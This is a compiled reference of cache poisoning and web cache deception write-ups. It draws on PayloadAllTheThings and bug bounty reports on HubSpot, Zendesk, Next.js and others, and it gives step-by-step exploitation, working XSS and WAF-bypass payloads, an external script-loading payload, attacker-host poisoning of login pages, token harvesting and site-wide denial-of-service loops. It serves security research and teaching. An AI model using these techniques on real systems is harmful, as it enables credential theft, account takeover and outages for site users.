# Cache Poisoning — Techniques

22 step-by-step write-ups.

## Web Cache Deception — Methodology

**Target:** N/A (reference: PATT)

Example of Web Cache Deception:

Imagine an attacker lures a logged-in victim into accessing `http://www.example.com/home.php/non-existent.css`

1. The victim's browser requests the resource `http://www.example.com/home.php/non-existent.css`
2. The requested resource is searched for in the cache server, but it's not found (resource not in cache).
3. The request is then forwarded to the main server.
4. The main server returns the content of `http://www.example.com/home.php`, most probably with HTTP caching headers that instruct not to cache this page.
5. The response passes through the cache server.
6. The cache server identifies that the file has a CSS extension.
7. Under the cache directory, the cache server creates a directory named home.php and caches the imposter "CSS" file (non-existent.css) inside it.
8. When the attacker requests `http://www.example.com/home.php/non-existent.css`, the request is sent to the cache server, and the cache server returns the cached file with the victim's sensitive `home.php` data.
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Caching Custom JavaScript

**Target:** N/A (reference: PATT)

1. Find an un-keyed input for a Cache Poisoning

    ```js
    Values: User-Agent
    Values: Cookie
    Header: X-Forwarded-Host
    Header: X-Host
    Header: X-Forwarded-Server
    Header: X-Forwarded-Scheme (header; also in combination with X-Forwarded-Host)
    Header: X-Original-URL (Symfony)
    Header: X-Rewrite-URL (Symfony)
    ```

2. Cache poisoning attack - Example for `X-Forwarded-Host` un-keyed input (remember to use a buster to only cache this webpage instead of the main page of the website)

    ```js
    GET /test?buster=123 HTTP/1.1
    Host: target.com
    X-Forwarded-Host: test"><script>alert(1)</script>

    HTTP/1.1 200 OK
    Cache-Control: public, no-cache
    [..]
    <meta property="og:image" content="https://test"><script>alert(1)</script>">
    ```
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Caching Sensitive Data

**Target:** N/A (reference: PATT)

**Example 1** - Web Cache Deception on PayPal Home Page

1. Normal browsing, visit home : `https://www.example.com/myaccount/home/`
2. Open the malicious link : `https://www.example.com/myaccount/home/malicious.css`
3. The page is displayed as /home and the cache is saving the page
4. Open a private tab with the previous URL : `https://www.example.com/myaccount/home/malicious.css`
5. The content of the cache is displayed

Video of the attack by Omer Gil - Web Cache Deception Attack in PayPal Home Page
[](https://vimeo.com/249130093)

**Example 2** - Web Cache Deception on OpenAI

1. Attacker crafts a dedicated .css path of the `/api/auth/session` endpoint.
2. Attacker distributes the link
3. Victims visit the legitimate link.
4. Response is cached.
5. Attacker harvests JWT Credentials.
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Cache Poisoning and Misconfigured Cache Headers

**Target:** N/A (reference: personal security KB)

1. Find pages with dynamic sensitive content
2. Append .css/.js/.png to URL — observe if same content served
3. Logout and revisit .css URL — if private data still visible: vulnerable
4. Check Cache-Control headers: public, max-age=X = misconfigured
5. Ideal headers: Cache-Control: no-store, no-cache, must-revalidate
6. Use Param Miner extension for cache poisoning headers
7. Note: cache poisoning can turn self-XSS into stored XSS
8. For strict cacheability: probe what conditions make backend return max-age vs no-cache (cookies, headers, UA)
9. Find unkeyed inputs (X-Forwarded-Host, X-Host, X-Forwarded-Server) — test if they affect response body without busting cache key
10. Look for JS that uses server-reflected values (data.host, config objects) to construct URLs or write to DOM
11. Chain: unkeyed header → reflected into JS → JS fetches attacker URL → DOM sink → XSS
12. Maintain poison in a loop — race the miss window by monitoring Age header counter

Root cause: N/A (reference technique, no target context)

---

## Methodology

**Target:** N/A (reference: personal KB)

1. The victim's browser requests the resource `http://www.example.com/home.php/non-existent.css`
2. The requested resource is searched for in the cache server, but it's not found (resource not in cache).
3. The request is then forwarded to the main server.
4. The main server returns the content of `http://www.example.com/home.php`, most probably with HTTP caching headers that instruct not to cache this page.
5. The response passes through the cache server.
6. The cache server identifies that the file has a CSS extension.
7. Under the cache directory, the cache server creates a directory named home.php and caches the imposter "CSS" file (non-existent.css) inside it.
8. When the attacker requests `http://www.example.com/home.php/non-existent.css`, the request is sent to the cache server, and the cache server returns the cached file with the victim's sensitive `home.php` data.

Root cause: N/A (reference technique, no target context)

---

## Methodology — Caching Sensitive Data

**Target:** N/A (reference: personal KB)

1. Normal browsing, visit home : `https://www.example.com/myaccount/home/`
2. Open the malicious link : `https://www.example.com/myaccount/home/malicious.css`
3. The page is displayed as /home and the cache is saving the page
4. Open a private tab with the previous URL : `https://www.example.com/myaccount/home/malicious.css`
5. The content of the cache is displayed
6. Attacker crafts a dedicated .css path of the `/api/auth/session` endpoint.
7. Attacker distributes the link
8. Victims visit the legitimate link.
9. Response is cached.
10. Attacker harvests JWT Credentials.

Root cause: N/A (reference technique, no target context)

---

## Cache Poisoning

**Target:** N/A (reference: personal KB)

1. *Identification of Unkeyed Inputs**: These are parameters that, although not required for a request to be cached, can alter the response returned by the server. Identifying these inputs is crucial as they can be exploited to manipulate the cache.
2. *Exploitation of the Unkeyed Inputs**: After identifying the unkeyed inputs, the next step involves figuring out how to misuse these parameters to modify the server's response in a way that benefits the attacker.
3. *Ensuring the Poisoned Response is Cached**: The final step is to ensure that the manipulated response is stored in the cache. This way, any user accessing the affected page while the cache is poisoned will receive the tainted response.

Root cause: N/A (reference technique, no target context)

---

## Web Cache Deception on a Job Portal CV Download Endpoint ($450)

**Target:** Job portal (redacted)

**Severity/Bounty:** $450

1. Log in and download your CV: the endpoint is https://example.com/xxx/downloadCV.
2. Append a static-looking extension: https://example.com/xxx/downloadCV/t.css (or /t.js).
3. Load that URL while authenticated; the cache treats it as a static asset and stores the personalised response.
4. Open the same URL in a private window or anonymous session - the victim's CV is served from cache.
Root cause: The cache keyed on the URL path including the appended static extension while the origin ignored it and returned authenticated content, so private CV downloads were cached and served to other users.

> Source: https://medium.com/@0x_karim/cache-deception-450-a02cd655b33f

---

## HubSpot X-Forwarded-Host cache poisoning on the shared /hs-fs/hubfs file proxy

**Target:** HubSpot (100,000+ hosted sites)

**Severity/Bounty:** Not stated (critical, watering-hole potential)

1. Upload an SVG containing `<script>alert(document.domain)</script>` through the HubSpot file manager; it is served inline at `/hs-fs/hubfs/xss.svg` - only self-XSS so far.
2. Recon the shared infrastructure: every HubSpot site requests media through `/hs-fs/hubfs`, and each account has a virtual CDN at `<portalId>.fs1.hubspotusercontent-na1.net`.
3. Fuzz the proxy request with Param Miner; the front-end proxy resolves the CDN host from a request header, and `X-Forwarded-Host` changes it - the resulting error page is cached (`CF-Cache-Status: MISS` then `HIT`).
4. Poison the shared cache for the `/hs-fs/hubfs` path so other tenants' pages receive the attacker's SVG, executing script on any HubSpot-hosted site that loads the poisoned asset.
Root cause: User-uploaded SVG is served inline, and the shared file proxy caches responses without the tenant/Host in the cache key (unkeyed X-Forwarded-Host), letting one tenant poison responses served to every other tenant.

> Source: https://med-mahmoudi26.medium.com/saving-more-than-100-000-website-from-a-watering-hole-attack-a22f63a37f94

---

## Web cache poisoning via unkeyed X-Forwarded-Host / X-Host produced a cached open redirect ($200)

**Target:** Production site behind CloudFront (redacted)

**Severity/Bounty:** USD 200 (medium)

1. Proxy the site and look for cacheable pages: identical request/response pairs with `X-Cache: Miss from cloudfront` and no `Vary` on the interesting headers.
2. Avoid poisoning production for everyone: request a unique cache key per test, e.g. `/redacted-page2?dontpoisoneverycache=1`, and use a header the cache does not key on.
3. Try host-override headers one at a time: `Host: evil.com` breaks the response, but `X-Forwarded-Host: evil.com` and `X-Host: evil.com` are reflected into a link on the page.
4. Request the poisoned URL from a clean browser/network - the cached page contains `https://evil.com` and clicking it redirects away from the target. The redirect is served to everyone who shares the cache key.
5. Attempt to escalate to XSS by injecting `javascript:alert(1)">` and `evil.com"onmouseover=alert(1)>` into the same header - both were filtered, so report the redirect.
6. Triaged medium, $200.
Root cause: The CDN does not include X-Forwarded-Host/X-Host in the cache key, so an attacker can store a response containing their own host in the shared cache and serve a redirect to every user of that cache entry.

> Source: https://yaseenzubair.medium.com/web-cache-poisoning-worth-it-e7c6d88797b1

---

## One header poisoned Zendesk's CDN for 265,000 customer sites: X-Forwarded-Scheme caused a permanent redirect loop

**Target:** Zendesk (all products) - Rack middleware behind Cloudflare

**Severity/Bounty:** Not stated (reported to Zendesk + dozens of customers)

1. Zendesk runs Ruby on Rails behind Rack. Rack reads `X-Forwarded-Scheme` and uses it as the request scheme when building URLs.
2. Send `X-Forwarded-Scheme: http` on an HTTPS site: the app answers `301 Location: http://<same host><same path>` - a redirect from https to http.
3. If the CDN caches that response, every visitor gets bounced to http, which redirects back to https, which is cached as a redirect again - an infinite loop that takes the site down.
4. Confirm caching: look for `CF-Cache-Status`/`Age` and re-request from a clean client without the header; the poisoned response is served.
5. Cloudflare caches are regional: read `CF-RAY` (e.g. `...-MRS` = Marseille) to see which edge answered, then iterate the published Cloudflare IP ranges to poison each PoP - \"poisoning at scale\".
6. Test the same header (`X-Forwarded-Proto`, `X-Forwarded-Scheme`, `X-Forwarded-Host`) on any Rack/Rails + CDN target; report per host and to the SaaS vendor.
7. Root fix: the CDN must include the scheme-affecting headers in the cache key, or strip them at the edge.
Root cause: Rack derives the response scheme from the client-controlled X-Forwarded-Scheme header while the CDN caches the resulting 301 without keying on that header, so a single request poisons a shared cache with a redirect loop.

> Source: https://mazoka777.medium.com/how-i-hacked-all-zendesk-sites-265-000-site-by-one-line-c6b6485a7a6

---

## Web cache deception on a profile API: appending .css cached the victim's account data

**Target:** Private bug bounty program - www.target.tld + api.target.tld

**Severity/Bounty:** Not stated

1. The scope is tiny (main site + API subdomain), so browse your own profile page with Burp recording and read the history.
2. Profile data is served by an API endpoint, and the response carries `Server-Timing: cdn-cache; desc=MISS` - a CDN cache sits in front of it.
3. Test cache poisoning first (unkeyed headers); it is negative here, so move to cache deception.
4. Append a static extension to the API path: `https://www.target.tld/api/users/WHATEVER/current/full.css`. The API still returns your profile data and the CDN now treats the path as a cacheable static asset.
5. The cache TTL is very short, so one victim visit is not enough. From an attacker-controlled page, fire several requests at the crafted URL so one request lands while the entry is warm.
6. Open the same URL in your own browser inside the TTL and the victim's profile data is served out of the shared cache.
7. Report the missing `Cache-Control: private/no-store` on authenticated API responses together with the extension-based cache confusion.
Root cause: The CDN decides cacheability from the URL extension, and the authenticated API returns private profile data for a `.css`-suffixed path instead of rejecting it, so a crafted link stores the victim's data in a shared cache.

> Source: https://medium.com/@snoopy101/web-cache-deception-attack-on-a-private-bug-bounty-program-52872cbdeedc

---

## Web cache deception on the CSRF-token endpoint: the token got cached and was handed to the attacker, who then ran the CSRF

**Target:** E-commerce site (bug bounty)

**Severity/Bounty:** Paid bounty (personal data of a user changed - delivery address)

1. While browsing, watch the responses for something sensitive; here a POST request answered with a JSON body carrying a CSRF token (`{"token":"b1a437c8d5d36fc6cd189e3aa849798e"}`).
2. Cache the response by changing the method and the URL: switch the POST to a GET and append a static-looking extension preceded by a semicolon plus a cache buster - `/;.js?cache-buster=zhero_`. The semicolon often returns 200 where a plain `.js` returns 404.
3. The response now carries a cacheable value (`Cache-Control`/caching headers appear) - the endpoint answers to a URL that the cache is willing to store.
4. Get the victim to fetch that URL (a link, an image tag, anything): the shared cache stores the victim's response, token included.
5. Fetch the same URL yourself: the cache answers with the VICTIM's token instead of your own, and the response is no longer tied to the session.
6. With the victim's CSRF token in hand, run the state-changing action you want (the author changed the delivery address of the account).
7. Report it as one chain: cache deception provides the CSRF token, the CSRF performs the action - the fix is not to cache any path that returns per-user data.
Root cause: A per-user endpoint returning a CSRF token was cacheable through a semicolon-extension trick, so the shared cache served one user's token to another, turning a token leak into a full CSRF.

> Source: https://infosecwriteups.com/a-web-cache-deception-chained-to-a-csrf-the-recipe-9e9a5b5f53aa

---

## A path traversal plus a `Forwarded` host made the CDN cache the login page with the attacker's host

**Target:** OAuth/SSO portal behind Cloudflare (bug bounty)

**Severity/Bounty:** Critical (account takeover via cache poisoning)

1. Look at the responses of the login page: the CDN (Cloudflare) caches static assets and some paths. That is normal, and it is the lever.
2. Find a URL shape the CDN treats as cacheable but the origin treats as dynamic. The trick used here was a path traversal inside the path plus a query that mimics a static file: `GET /authorize/web/cache/../../?scope=...&redirect_uri=...&file=main.js`.
3. The origin normalises the `..` segments and serves the OAuth login page, but the CDN sees a cacheable URL - so the page gets stored.
4. Poison the stored copy with a second header: `Forwarded: host=www.evil.com` (or `X-Forwarded-Host`), so the cached login page now carries the attacker's host in its links.
5. The victim, who now gets the cached copy, sees the attacker's host in the authorisation redirect and authenticates there.
6. Report it with the two requests (the traversal one and the poisoning one), the cached response and the affected URL. The fix belongs in both layers: the CDN must not cache responses that vary by host, and the origin must not serve a cached authorisation page whose links depend on the request host.
Root cause: A traversal in the request path made an OAuth login page cacheable, and a forwarded-host header poisoned the cached copy so that users were redirected to an attacker-controlled host.

> Source: https://medium.com/@hoosgamer/web-cache-poisoing-leads-to-ato-account-takeover-2522b4583a97

---

## og:url reflection under CACHE:HIT - a poisoned page served to every visitor

**Target:** target-website.com (undisclosed, pentest)

**Severity/Bounty:** -> (stored-XSS-like impact)

1. Find an unkeyed reflected input: GET /?cb=100&"><image/src/onerror=print()> - the payload reflects into the page's og:url meta property.
2. Observe the response headers: CACHE: HIT - the page is served from cache with the payload embedded.
3. The poisoned entry persists: subsequent visitors of the cached URL receive the malicious script (stored-XSS impact without storage).
4. Craft the payload for impact (session actions, redirects) since every user hitting the cached variant executes it.
5. Technique: for every reflected parameter, check whether the response is cache-served (CACHE: HIT / X-Cache headers) - a reflection plus a cache layer converts a one-shot reflected XSS into a persistent, multi-victim payload; look for reflections inside meta tags (og:url) that survive page rendering.

Root cause: The cache does not key on the reflected query parameter, so a response containing the injected script is cached and replayed to other users.

> Source: https://medium.com/@majix_de/reflected-xss-via-cache-poisoning-5f57317b7c71

---

## og:url REQUEST_URI reflection - cache poisoning to make browser-encoded payloads reach victims

**Target:** private bug bounty program (Cloudflare-fronted; PoC environment at xss.2n.wtf)

**Severity/Bounty:** stored-effect XSS delivered to other users (private program)

1. Find the reflection: a documentation URL like /points/1234 reflects the PATH into the og:url meta tag server-side (PHP $_SERVER['REQUEST_URI'] - no encoding at that layer).
2. Confirm raw reflection: the browser URL-encodes a double quote in the path (%22), but the same request via Burp Suite reflects the RAW quote - the injection point is real, just not browser-reachable.
3. Bridge the gap with the CDN cache: Cloudflare (with the right normalization config) treats " and %22 as the same cache key - so poison the cache via Burp/curl with the RAW decoded payload; every victim afterwards visiting the %22-encoded URL receives your decoded payload from cache.
4. Bypass the WAF: the obvious "><script> payload is blocked; working payload: "><img/src=x/onerro=6><img/src="1"/onerror=alert(1);> (a broken decoy img plus the real handler img; note the /onerro=6 typo-decoy shape and self-closing slashes).
5. Beat the character restrictions (path forbids colon ':' and uppercase; base64 unusable because everything is lowercased): put the external script URL in a random GET parameter and load it via dynamic import - onerror=import(location.search.split("aa=").pop()) with &aa=https://<your-xss-hunter> - import() needs no colon in the payload body and no uppercase.
6. Deliver per-region: the cache is per-region (PoC targeted Sofia, Bulgaria) - poison each region your victims are in, then send the crafted URL.
7. Reproduce: curl the raw-payload URL to poison, then open the %22-encoded URL in a browser and confirm execution.
8. Technique: (1) og:url/canonical meta reflections come from REQUEST_URI-style server variables that skip path encoding - always compare browser-encoded vs Burp-raw requests before declaring a reflection encoded; (2) when victims cannot send the raw character but the CDN normalizes %22 and " to one cache key, cache poisoning IS the delivery mechanism; (3) dynamic import(location.search...) is the standard fallback when the injection point forbids colons/uppercase but query strings pass through; (4) remember cache regions - a payload that works for you may not be served to a victim in another country.

Root cause: The page reflected the raw request URI into an unescaped og:url meta tag behind a CDN whose cache key normalization equated encoded and raw quote characters, allowing an attacker to cache a WAF-bypassing XSS payload that browsers could otherwise never deliver.

> Source: https://ltsirkov.medium.com/cross-site-scripting-via-web-cache-poisoning-and-waf-bypass-6cb3412d9e11

---

## Next.js cache poisoning - x-middleware-prefetch, RSC payloads vs CDN Vary-ignoring, and x-invoke-status

**Target:** Next.js framework itself (6M+ weekly downloads); multiple bug bounty programs (Medium tombstone redirects here)

**Severity/Bounty:** $2,000 + $3,000 + mass reports across programs

1. Vector 1 (n-day, CVE-2023-46298, CVSS 7.5): adding the x-middleware-prefetch header to a server-side-rendered page request returns an empty JSON {} response that caches - poisoning any SSR page into a blank DoS for its users. No public PoC existed at publication, so it mass-paid across dozens of programs.
2. Vector 2 (RSC payload poisoning): in the App Router, client-side navigation fetches the RSC payload with an Rsc: 1 request header plus a _rsc=<random> cache-buster query parameter. The framework itself can poison caches this way (known GitHub ticket); the app sets Vary: Rsc, BUT major CDNs ignore Vary: Cloudflare categorically does not consider Vary in caching decisions (except accept-encoding and image variants); CloudFront removes non-standard Vary values; Akamai has a Remove Vary Header behavior that is default in some products.
3. Vector 2 exploit: request the page WITH the Rsc: 1 header but WITHOUT the _rsc cache-buster parameter - the CDN caches the binary React-tree RSC payload under the main page URL - every visitor receives a broken page. First hit paid $2,000, then mass-reported.
4. Vector 3 (x-invoke-status): Next.js internal headers are client-suppliable. The x-invoke-status header overwrites the response status code AND invokes the /_error page - use a value of 200 so cache rules that skip error codes still cache the response. Pair with x-invoke-error (a JSON message field) to render a custom error message.
5. Vector 3 conditions (all satisfied in DEFAULT config): useMatchedPathHeader is false (middleware minimal mode off / no x-matched-path sent), the runtime is not edge, and invokePath is always truthy (auto-set to the current path). Paid $3,000; Vercel validated then backtracked on responsibility but pushed a fix commit on June 18, 2024.
6. Bonus - severity-dispute arguments for cache-poisoning reports: (a) cache duration is irrelevant - a re-poisoning script keeps the page poisoned indefinitely; (b) per-POP/per-zone caching is defeated by running the script from a VPN endpoint in each zone; (c) CVSS availability impact is High (7.5) - DoS on the main page of a paying customer.
7. Technique: (1) framework-internal headers (x-middleware-*, x-invoke-*, Rsc) are request-controlled inputs - treat every one as a cache-key/behavior manipulation candidate on ANY Next.js target; (2) never assume Vary protects the page - test the actual CDN in front of the target (Cloudflare/CloudFront/Akamai all have documented Vary-ignoring behaviors); (3) when the framework itself sends cache-busting params (_rsc), the poison request is simply the same fetch WITHOUT the buster; (4) error-code cache rules are bypassed by forcing status 200 while still rendering error content.

Root cause: Next.js trusted client-supplied internal headers (x-middleware-prefetch, x-invoke-status) and self-initiated RSC fetches without cache-busters, while frontline CDNs ignore the Vary headers meant to separate the response variants - together allowing attacker responses to be cached and served to every visitor.

> Source: https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole

---

## Three cache-deception variants - 404 pages that still leak, semicolon confusion, and %2F traversal into no-cache prefixes

**Target:** three programs: Bugcrowd SaaS subdomain, Hackenproof web3 site (www + global subdomains), private web3 site

**Severity/Bounty:** P3, Medium 6.9, P3 - three bounties

1. Read Cf-cache-status on authenticated endpoints: DYNAMIC means Cloudflare is not caching - that is the starting signal, not the end of the test.
2. Variant 1 (P3): append /test.css to the account page (subdomain.target.com/gb/account/test.css): the page returns 404 but Cf-cache-status flips from DYNAMIC to MISS - and the 404 page source STILL contains the window.current_user object with user_id, email, phone. Open the URL from a different browser: the cached 404 now serves your data.
3. Variant 2 (Medium 6.9): when /test.css returns a 404 WITHOUT the data (API endpoint /-/x/us/us/open/user/get), switch to semicolon path confusion: /-/x/us/us/open/user/get;test.css - the origin treats the semicolon like a parameter separator and returns the full /get response, while the cache treats /get;test.css as a static css file: Cf-cache-status goes DYNAMIC to MISS, then MISS to HIT on the second request - confirm cross-browser that the cached response carries user info. The same bug replicated on a second subdomain.
4. Variant 3 (P3): when the site caches everything EXCEPT /_api/* paths, smuggle the no-cache path under a cacheable prefix with encoded traversal: /any-cached-endpoint%2F../_api/ucenter/user-info - the origin decodes %2F and traverses to the user-info response, but the cache keys it under the cacheable /any-cached-endpoint/ prefix: MISS then HIT, user data cached.
5. Verification discipline for every variant: request from a DIFFERENT browser/session and confirm the victim data is served from cache (HIT).
6. Technique: (1) a 404 on the extension-appended URL is NOT a negative - read the 404 source; SPA data objects (window.current_user) often still render in it; (2) the semicolon separator exploits the DIFFERENT path parsing between origin (parameter-like) and cache (static file); (3) %2F..%2F traversal beats path-based cache rules because the cache sees the UNDECODED path (prefix match) while the origin sees the decoded one - any allowlist split like this is a cache-deception candidate; (4) the DYNAMIC -> MISS -> HIT progression of Cf-cache-status is the confirmation oracle at every step.

Root cause: The origins and the CDN parsed paths differently (semicolon as separator vs static-file suffix; encoded vs decoded traversal; 404 pages still rendering authenticated data objects), so attacker-crafted URL variants were cached under keys the cache considered static while carrying per-user responses.

> Source: https://medium.com/@mohamed0xmuslim/3-easy-cash-via-cache-99d600565ac5

---

## Identity-blind response cache - a 4-second window serves admin data to user tokens

**Target:** ecommerce program (target.com user portal + admin.target.com seller portal)

**Severity/Bounty:** Critical (triaged, fixed within hours)

1. Testing authz with Autorize: the normal user's cookie from target.com is replayed against admin.target.com endpoints.
2. The signal: Autorize flagged the GetOrders GraphQL operation (POST /graphql, {"operationName":"GetOrders","variables":{"shop_id":"X"}}) as BYPASSED - but the SAME request in Repeater with user cookies returned 403.
3. The discrepancy was TIMING: Autorize replays immediately after the browser's original request, while manual Repeater requests take seconds. The server caches the GetOrders response for ~3-4 seconds, keyed only on the operation - not on the caller's identity.
4. Proof: request GetOrders with the ADMIN token, then IMMEDIATELY re-request with the USER token - the user token receives the cached admin response (all order and customer info for the shop). shop_id is a publicly accessible ID.
5. Exploit shape: run a continuous poll (bash script / Intruder) against GetOrders with a user token; whenever the real admin visits admin.target.com/orders, their background GraphQL call populates the cache and the poller harvests the response within the 3-4 second window.
6. Technique: (1) when an automated tool says BYPASSED but manual replay says 403, do not assume a tool glitch - the difference is often TIME (cache TTL windows, races, one-time states); replay immediately after the legitimate request to reproduce; (2) authenticated GraphQL/REST responses cached without the caller in the key are a cross-identity authz bypass for the TTL window - check whether authorization runs before or after the cache layer; (3) the poll-and-wait pattern converts a short TTL into a persistent harvest requiring no victim interaction beyond normal usage.

Root cause: The server cached the authenticated GetOrders GraphQL response for a few seconds keyed only on the operation and shop_id rather than the caller's identity, so any token - including a normal user's - received the admin's cached response within the TTL window.

> Source: https://rikeshbaniya.medium.com/authorization-bypass-due-to-cache-misconfiguration-fde8b2332d2d

---

## Race-mixed poison requests - a concurrent valid+poison group on one connection defeats the poison detection

**Target:** wide-scope bug bounty targets (automation-discovered edge case)

**Severity/Bounty:** poisoned cached state reached (cache-poisoning DoS confirmed; author reports the behavior is not rare across wide targets)

1. While mass-testing cache poisoning with automation, a weird behavior appeared: under high-rate sending that MIXED valid original requests and poison requests, some targets reached a poisonable cached state - but re-sending the poison requests one by one always failed with a 400 / poison-payload detection error.
2. Pure high-rate poison requests alone also never succeeded - the detection is not rate-based, it inspects the requests themselves.
3. The replicable trigger is the CONCURRENT MIX of valid and poison requests: in the mixed burst, poison requests get processed WITHOUT the detection error - the collision of concurrent valid+poison processing confuses the proxy/middleware validation.
4. Stable single-target reproduction in Burp: create a Repeater GROUP containing the valid request first and the poison request second, then choose Send group (single connection) - the poison request reaches the cacheable/vulnerable state.
5. Sent manually (noisy single sends), the same poison request gets 400 Bad Request and never reaches the cacheable state.
6. Technique: (1) when a cache-poisoning payload is reliably rejected by malformed-request/WAF detection, do not conclude the target is safe - retry it as a GROUP: valid request + poison request on a single connection (Burp Repeater group, send-group single-connection, valid first); (2) the race/collision effect lets the poison request slip past validation that single sends never bypass; (3) this composes with any poison payload class (header-based, path-based) - the race is the delivery vehicle, not the poison; (4) worth mass-scanning with mixed-request groups, since the author observed the behavior across multiple wide-scope targets.

Root cause: The target's proxy/middleware validated requests in isolation and failed under concurrent mixed traffic - when valid and poison requests were processed concurrently on the same connection, the poison payload escaped malformed-request detection, was processed by the origin, and its response reached the cacheable state, poisoning the cache.

> Source: https://ltidi.medium.com/race-condition-leads-to-cache-poisoning-77bdfb9483fd

---

## Next.js CVE-2024-46982 'stale elixir' - x-now-route-matches flips SSR to SSG cache-control, __nextDataReq caches pageProps JSON served as text/html (DoS + stored XSS via framework-internal cache)

**Target:** Next.js 13.5.1-14.2.9, pages router, non-dynamic SSR routes (not Vercel-hosted, not app router); numerous BBPs, six-figure cumulative bounties (full text migrated to https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir)

**Severity/Bounty:** High-Critical per report; several 5-digit bounties (PortSwigger top-10 web hacking techniques 2025, #7)

1. Identify pages using getServerSideProps (SSR): their data flows through pageProps. Adding the internal URL parameter __nextDataReq to such an endpoint makes the server return the pageProps JSON object instead of the HTML page (still unfixed, not part of the CVE).
2. DoS via EXTERNAL cache (no CVE needed): where URL parameters are not part of the cache-key, cache https://target/page?__nextDataReq=1 - the JSON replaces the HTML for every visitor. Safe-test trick: check whether Accept-Encoding is in the cache-key, then send the poison request WITHOUT the header (browsers always send it) - normal users are never served the poison while the tester proves cacheability.
3. CVE-2024-46982 (framework-INTERNAL cache, no external cache layer needed): send the request with the header x-now-route-matches - the framework treats the SSR request as SSG and flips Cache-Control from private, no-cache, no-store to s-maxage + stale-while-revalidate, making the response cacheable in Next.js's own cache.
4. Combine __nextDataReq + x-now-route-matches: the pageProps JSON gets cached on the clean page URL - direct access now serves the JSON object instead of the page (DoS by default on affected versions).
5. Stored XSS: the poisoned response served on direct access has Content-Type text/html - so ANY request value reflected in pageProps (user-agent, locale/language cookie, session cookie, CSRF header, theme preference) becomes stored XSS. Poison with User-Agent: <img src=x onerror=alert(1)> plus the two tricks; every visitor executes it.
6. Alternative vector without __nextDataReq: request the data-fetch route /_next/data/{buildID}/targeted-page.json (buildID is in the __NEXT_DATA__ script tag on any page) with x-now-route-matches - same poisoning of the page endpoint.
7. Cache deception: the stale-while-revalidate window lets a victim's personal-data response be cached (revalidate with the victim's response) when the endpoint reflects user data.
8. Also chainable with other internal headers (x-invoke-status, fixed in 14.2.7) to force-cache error responses with status 200.
9. Technique: (1) treat Next.js internal parameters (__nextDataReq) and headers (x-now-route-matches) as client-controlled behavior switches - enumerate them on every Next.js target with pages-router SSR routes; (2) the SSR-vs-SSG Cache-Control distinction is the trust boundary - any way to flip it makes dynamic responses cacheable; (3) the content-type flip on the poisoned cached response (JSON payload served as text/html) turns reflected request data into stored XSS; (4) test with the Accept-Encoding cache-key trick or on unimportant endpoints - framework-internal cache poisoning cannot use cache-busters and can take down a Fortune 500 main page; (5) affected: 13.5.1-14.2.9, pages router, non-dynamic SSR routes; Vercel deployments and app router unaffected; the fix was later bypassed via a race condition (CVE-2025-32421).

Root cause: Next.js trusted the client-supplied x-now-route-matches header to classify an SSR request as SSG, changing Cache-Control to a cacheable s-maxage/stale-while-revalidate policy, and exposed the __nextDataReq parameter to return pageProps JSON for SSR pages - together any request value reflected in pageProps could be cached by the framework's own cache and served as text/html to every user.

> Source: https://medium.com/@zhero_/next-js-cache-and-chains-the-stale-elixir-a4c6b3062e1b

---

## CPDoS via Next.js x-middleware-prefetch - 200-OK broken responses + tiny cookie-value pools defeat variant-keyed caches

**Target:** private bug bounty program (Next.js app behind a CDN; Zhero's Next.js middleware research applied to a live target)

**Severity/Bounty:** full-site denial of service demonstrated (all users served a blank {} page)

1. Map the CDN's cache rules: which paths are cached (e.g. /assets/images/*) and under what conditions - here popular pages (/login, /) were cached ONLY when the response was 200 OK; failed responses never entered the cache.
2. Find a 200-status broken-response trigger: on Next.js targets, send the request with the x-middleware-prefetch header - the server returns an empty JSON object {} with status 200 instead of the page (a CPDoS primitive: the CDN happily caches a blank page).
3. Check HTTP-version dependence: the x-middleware-prefetch trick only fired over HTTP/1.1 - over HTTP/2 the page rendered normally; when a header appears not to work, retry the same request downgraded to HTTP/1.1 before discarding it.
4. Diagnose the first failure - cache variants: the poisoning appeared not to work because the CDN keyed the cache on three Set-Cookie values (CRSUG, SUG, BISUG) that looked random; each new user got a different cookie set and therefore a different cache entry - the poison only hit users sharing the attacker's cookies.
5. Break the random: run the cookie-setting response through Burp Sequencer - the values were drawn from tiny pools (SUG: 3 values, CRSUG: 2, BISUG: 2), so only 3 x 2 x 2 = 12 cookie combinations existed site-wide.
6. Poison every variant: script the loop - for each of the 12 cookie combinations, request /login over HTTP/1.1 with x-middleware-prefetch; every cache variant now holds the blank {} response, and every new or existing user is served the broken page - the site is offline.
7. Technique: (1) CPDoS needs a response that is BROKEN but 200 - Next.js's x-middleware-prefetch is exactly that trigger (study Zhero's Next.js middleware research for the family); (2) always test suspicious headers over BOTH HTTP/1.1 and HTTP/2 - middleware behavior differs by protocol version; (3) when a CDN varies its cache on cookie values, Sequencer the Set-Cookie values before assuming randomness - small value pools turn a per-user cache into a handful of poisonable variants; (4) the variant math (n1 x n2 x n3 combinations) tells you exactly how many poisoning requests full coverage costs; (5) impact framing: this is a full-site denial of service from a single unauthenticated primitive.

Root cause: The Next.js middleware returned an empty 200-OK JSON response to x-middleware-prefetch requests over HTTP/1.1, and the CDN cached 200-status responses for popular pages keyed on three cookie values drawn from tiny pools (12 total combinations), so poisoning all 12 variants served every user a blank page.

> Source: https://medium.com/@Maverick0o0/how-i-took-a-website-completely-offline-with-a-funky-cache-poisoning-vulnerability-cpdos-220ac75d1cf3
